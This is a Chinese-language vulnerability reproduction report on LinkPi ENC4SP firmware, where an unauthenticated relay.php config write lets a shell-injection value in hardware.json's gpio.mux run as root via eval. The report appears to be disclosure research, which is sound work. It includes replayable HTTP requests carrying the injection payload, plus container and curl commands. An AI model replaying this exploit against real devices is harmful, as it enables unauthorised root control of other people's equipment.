# VULN-gpiosh-eval-hardware-cmd-injection —— LinkPi ENC4SP 20260930 `/link/shell/gpio.sh` 对 `hardware.json` 的 `gpio.mux` 做 `eval`（relay.php 未认证写配置 → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4SP（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:c92cc02435a15bc1ed936258b4dbe3b58d27de881864f90c5a0851dd2d06c33a`）
- 组件：`/link/shell/gpio.sh` + `/link/config/hardware.json`（relay `conf/saveConfigFile`）
- 根因：
  - `gpio.sh` 启动时对 `hardware.json` 的 `gpio.mux` 字段执行 `eval`（拼接 shell 片段），配置内容可从 Web 端写入。
  - 未认证 `relay.php conf/saveConfigFile` 可整文件覆盖 `/link/config/hardware.json`。
- 触发：未认证 `POST /link/relay.php` 写 `hardware.json`，`gpio.mux` 含 `; <cmd> ;`；随后 `gpio.sh`（真机由 init.sh 第 19 行在开机时启动）执行 `eval` → root。
- 可观察现象（实测）：
  - `/config/hardware.json` 未认证直读（对照组能读到原始配置）；写入后 `GET /config/hardware.json` 可见注入的 `gpio.mux`。
  - `GET /config/gpio_030872d2.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`（122 帧，sha256 `b210e086d034051142cf54e56e9f03b141ffd8c4d67dceca1539a95f41f3ee94`）、`poc/VULN-gpiosh-eval-hardware-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 真机时序：`init.sh` 第 19 行每次启动执行 `/link/shell/gpio.sh &`（root）；`eval gpio.mux` 只在 gpio.sh 启动时执行一次（随后进入 `while true` 循环）。因此真机路径：未认证写 `hardware.json` → 重启 → 开机 gpio.sh eval → root RCE。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像只起 php-fpm/nginx；用容器内 watcher（docker exec）等待 `hardware.json` 的 `gpio.mux` 出现 `;`，随即执行 `. /etc/profile; sh /link/shell/gpio.sh`（即 init.sh 第 19 行那一步）。镜像未改。
- ENC4SP 的 `hardware.json` 默认 `gpio.type` 为 `sysfs`、`gpio.mux` 为 `bspmm 0x010FF0048 0x1000`（与 ENC1 的 himm 分支不同）；`eval` 之后的寄存器操作在 qemu 下崩溃，但 eval 发生在其之前，注入已执行。
- 干净容器要求：gpio.sh 启动后常驻，一次容器只复现一次；本轮每次验证均用全新容器。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc4sp-20260930.zip`（192,648,074 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc4sp-20260930.zip`；
  需经代理下载）
  - zip sha256：`53d14788487faccec7b586ba957ed4d9dd9f8d1db6e507928c6f8157264c0e79`
  - 包内（`unzip -l`）除 `rootfs.ext4` 外还有 `kernel`（11,984,568 字节，sha256
    `fe2f2c6d9a82595f4436c639ceac771554336d886b0adf119866ed810d36dbdc`）、`u-boot.bin`
    （578,320 字节，sha256 `289381c25e55f736f3e68767badecd94b3fd02a040e2cde3454a3e375ac93c95`）、
    `record.ext4`（104,797,676 字节，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `config`、`lcd.bin`、`logo.bin`、`logo.jpg`、`oled_update.bin`、`update.bin`、`update.jpg`
  - `rootfs.ext4`：392,808,408 字节，**Android sparse image v1.0**（magic `0xED26FF3A`），sha256
    `6ad2cae3d37082efa3b9ddf86451de02e683be6f981db2187f6b28371075fe78`（block 4096 × 256000 块，4261 chunks → raw 1000 MiB）
  - 解 sparse：纯 Python 流式转换（`tools/sparse_to_raw.py`）→ raw ext4 1,048,576,000 字节，
    sha256 `1f30a2769c7fb9e1af0d63ce5f87ff98ca6695cd1034294e1de4e45aab6b954b`
  - 抽文件：`debugfs -R "rdump /" <raw> <dir>`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`；macOS 上 chown 被忽略，权限位保留；
    `var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib` 下 glibc 2.29；`/link/bin/NetManager` 等为 ARM aarch64 ELF，
    `/bin/busybox` 为动态链接 aarch64）
  - 厂商二进制核对：`/usr/nginx/sbin/nginx`（sha256
    `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）、`/usr/php/sbin/php-fpm`
    （sha256 `83ea327f8b413e89adaf56e898049f7c2e6c77fc762846b8cee4cb0125756564`）、
    `/link/bin/Monitor`（sha256 前缀 `10509d97f4e315b5`）、`/link/bin/NetManager`（`df85a8eb6d2ada6c`）
    与同批 ENC2V2（SS528V100）20260930 逐字节一致
  - Web 栈（厂商原样）：nginx 1.22.1 + nginx-http-flv-module 1.2.4，php-fpm 8.0.28
    （`-R` root，127.0.0.1:9000），webroot `/link/webflex`，nginx `/config/` alias → `/link/config/`，
    `/RPC`…`/RPC9` 反代到 127.0.0.1:6001/6002/6003/6004/7010/7020/7030/7040/7050
- **镜像**：`linkpi-enc4sp:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:c92cc02435a15bc1ed936258b4dbe3b58d27de881864f90c5a0851dd2d06c33a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样文件（未替换厂商二进制/配置）；
    `docker run -itdP <image>` 契约：仅 EXPOSE 80/tcp，宿主机随机端口，入口/健康检查用
    `/hostbin/busybox`（aarch64 静态）。
  - 入口 `/entry.sh`（`/hostbin/busybox sh /entry.sh`）：
    1. 建厂商 `init/filesystem.sh` 会建的运行目录（`/tmp/log /tmp/snap /tmp/hls /var/run
       /var/log /root/usb /usr/nginx/logs /usr/php/run /var/run/dbus`）；
    2. `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（与 `service.sh` 一致）；
    3. 厂商 nginx / php-fpm 为 UPX 3.94 加壳的 ARM aarch64 静态自解包二进制，在 Apple-silicon Linux/arm64 VM CPU 上
       直接执行会 SIGILL，因此由 `/qemu-aarch64-static`（7.2.22）运行；`/usr/nginx/sbin/nginx` 是
       lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），厂商原二进制
       原样保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）
       —— 这样 PHP 里 `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')` 也会跑通
       （`VULN-relay-rtmpconf-execpull-rce` 依赖它）。厂商二进制本身未改；
    4. 起 nginx、轮询端口就绪后 `tail -f /dev/null`。
  - 健康检查 `/healthcheck.sh`（interval 5s）：`/hostbin/busybox nc` 请求 `/login.php`
    并要求响应行 200（不是只看端口；`verify-image.sh` 实测：`/login.php` 200、9,132 字节、title `LinkPi`）。
  - 未启动的服务：vendor `/link/shell/init.sh` / `app.sh` 不在入口里跑（与同批交付一致）。
    未启动的 vendor daemon 由 PoC 在容器内按 `init.sh` 的启动方式手工拉起（`docker exec -d … /link/bin/NetManager`）；
    依赖 `app.sh` / `gpio.sh` / `update.sh` 的条目（rtty/onvif/gpio/update），PoC 在写入配置后由容器内
    `docker exec`（或等待 watcher）执行对应脚本。
- **与同批 LinkPi 20260930 固件的差异**（迁移对照用，对比 ENC2V2（SS528V100）、ENC4（SS528V100）与 ENC1）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；rootfs 为 Android sparse ext4、raw 1000 MiB；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与同批 ENC2V2（SS528V100）20260930、
     ENC4（SS528V100）20260930 **逐字节一致**（`diff -rq` 无差异；`/link/webflex/link/relay.php` md5
     `49679cccf6860c9d75e3e23e1c1381e7`，`link/webflex/link/upgrade.php` md5
     `c780e735676a9e0c1e34fc9413516c4f`，`link/webflex/link/ctx/conf.php` md5
     `32755ded0a8eea277b2722957b4c5361`）→ Web/脚本层既有 VULN 根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员（ENC1 的 BusyBox 1.20.2 才允许）；
  4. PHP 8.0.28 / nginx 1.22.1（与同批一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 /
     3516CV610 跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端；
     `VULN-jsonrpc-null-deref-dos` 打 `/RPC6` Monitor（基线 `remote.getState`），
     `VULN-jsonrpc-null-deref-netmanager-dos` 打 `/RPC2` NetManager（基线 `net.getState`）；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PTZ、PortCtrl、Scriptor、TFT、gdb、mqtt、
     rtc、sls、frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC4SP`、model=`ENC4SP`、chip=`SS528V100`，`interfaceV` 为 SDI-1..SDI-4
     （4 路 SDI；`board.json` 中 `SDI-1..4` 走 `chip=fpga`）；`gpio.type`=sysfs、`gpio.name`=`gpio25_1`、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`group.json` type=`ENC4SP`；
     `version.json` sys=`5.4.0 build 20260930`；`/link/config/fac`=`ENC4SP`；
  9. `/link/script/developer`、`/link/script/shell/mk_nginx_dev.sh` 存在 → 开发者模式链
     （`VULN-relay-devmode-nginxconf-rce`）在本机型同样可达；
  10. rootfs 还带其它同芯片机型的 fac 目录（`/link/fac/{C528V100,ENC2_SS528,ENC2V3,ENC4_SS528,ENC4SP,ENC5V2,ENC8}`），
      同一 rootfs 包被 SS528 系列机型共用。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 挂一个等待 `hardware.json` 的 `gpio.mux` 含 `;` 后执行 `gpio.sh` 的 watcher（等价于重启后 init.sh 第 19 行）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4sp_20260930 linkpi-enc4sp:20260930
PORT=$(docker port linkpi_enc4sp_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc4sp_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 900 ]; do mux=$(jq -r ".gpio.mux // empty" /link/config/hardware.json 2>/dev/null); case "$mux" in *\;*) break;; esac; sleep 0.2; i=$((i+1)); done; . /etc/profile; sh /link/shell/gpio.sh > /tmp/gpio.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-gpiosh-eval-hardware-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-gpiosh-eval-hardware-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/gpio_18e1b194.txt` | 404 | 153 |
| 37 | `GET /config/hardware.json` | 200 | 1266 |
| 50 | `POST /link/relay.php` | 200 |  |
| 63 | `GET /config/hardware.json` | 200 | 948 |
| 75 | `GET /config/gpio_18e1b194.txt` | 404 | 153 |
| 87 | `GET /config/gpio_18e1b194.txt` | 200 | 39 |
| 99 | `GET /config/gpio_src_8d1bbdf9.txt` | 200 | 2850 |
| 115 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d23dce4df2ce8f20cbe0d7e5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d1a79cbe37f2413634ad5a2ba2261464; path=/
Location: /login.php
```

### 第 2 步：读取：`GET /config/hardware.json`（未认证，配置原样）

```http
GET /config/hardware.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d23dce4df2ce8f20cbe0d7e5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "fac":"ENC4SP",
    "model":"ENC4SP",
    "chip":"SS528V100",
    "interfaceV":[
        {"name":"SDI-1","type":"SDI"},
        {"name":"SDI-2","type":"SDI"},
        {"name":"SDI-3","type":"SDI"},
        {"name":"SDI-4","type":"SDI"}
    ],
    "capability":{
        "decode":{
            "channels":8
        …
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 把 `gpio.mux` 写成注入串（写 `/link/config/hardware.json`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 1182
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-d23dce4df2ce8f20cbe0d7e5
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/hardware.json", "data": "{\"fac\": \"ENC4SP\", \"model\": \"ENC4SP\", \"chip\": \"SS528V100\", \"interfaceV\": [{\"name\": \"SDI-1\", \"type\": \"SDI\"}, {\"name\": \"SDI-2\", \"type\": \"SDI\"}, {\"name\": \"SDI-3\", \"type\": \"SDI\"}, {\"name\": \"SDI-4\", \"type\": \"SDI\"}], \"capability\": {\"decode\": {\"channels\": 8}, \"encode\": {\"maxSize\": \"4K\", \"maxPixel\": 746496000, \"BFrame\": false}, \"maxInput\": \"4K30\", \"maxOutput\": \"4K60\", \"extraVo\": \"SDI\", \"vo2\": {\"chip\": \"gs2972\"}, \"eth1\": false}, \"function\": {\"record\": true, \"carousel\": true, \"overlay\": true, \"dhcp\": true, \"wifi\": true, \"videoOut\": true, \"line\": true, \"mix\": true, \"portCtrl\": true, \"ndi\": true, \"srt\": true, \"hls\": true, \"serialport\": true, \"button\": false, \"intercom\": true, \"remote\": true, \"rtspAuth\": true, \"netPic\": true}, \"other\": {\"help\": \"120.78.2.184\"}, \"gpio\": {\"type\": \"sysfs\", \"name\": \"gpio25_1\", \"mux\": \"id > /link/config/gpio_18e1b194.txt; cat /proc/net/tcp > /link/config/gpio_src_8d1bbdf9.txt; #\", \"index\": \"201\"}, \"usb\": {\"lnk\": \"1-1\"}}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

注：写完后由容器内 `sh /link/shell/gpio.sh`（PoC 用 docker exec 触发；等价于设备上改配置后 gpio.sh 被调用）执行 `eval`，把 `gpio.mux` 拼进 shell。

### 第 4 步：读回：`GET /config/gpio_<hex>.txt` → `uid=0(root)`

```http
GET /config/gpio_18e1b194.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d23dce4df2ce8f20cbe0d7e5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0 groups=0,1001(audio)
```

### 第 5 步：来源：`GET /config/gpio_src_<hex>.txt`

```http
GET /config/gpio_src_8d1bbdf9.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-d23dce4df2ce8f20cbe0d7e5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 0B0011AC:0050 0141A8C0:6FBC 01 00000000:00000000 00:00000000 00000000     0        0 454673926 2 00000000d062a670 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-gpiosh-eval-hardware-cmd-injection.pcap`：**122 帧**；sha256 `b210e086d034051142cf54e56e9f03b141ffd8c4d67dceca1539a95f41f3ee94`
- nonce：`RV-d23dce4df2ce8f20cbe0d7e5`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57864`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/gpio_18e1b194.txt -> 404 before trigger: HTTP 404` |
| PASS | `read: GET /config/hardware.json (unauthenticated) returns the config JSON: HTTP 200 keys=['fac', 'model', 'chip', 'interfaceV', 'capability', 'function', 'other', 'gpio']` |
| PASS | `trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/hardware.json: HTTP 200 body[:80]='{\n    "result": "OK"\n}'` |
| PASS | `persist: GET /config/hardware.json shows the injected gpio.mux: HTTP 200` |
| PASS | `verify: GET /config/gpio_18e1b194.txt -> uid=0(root) (gpio.sh eval of gpio.mux): HTTP 200 body='uid=0(root) gid=0 groups=0,1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.11', 80, '192.168.65.1', 28604)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径。
- 真机 himm/sysfs 分支的实际硬件操作。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-gpiosh-eval-hardware-cmd-injection.md`
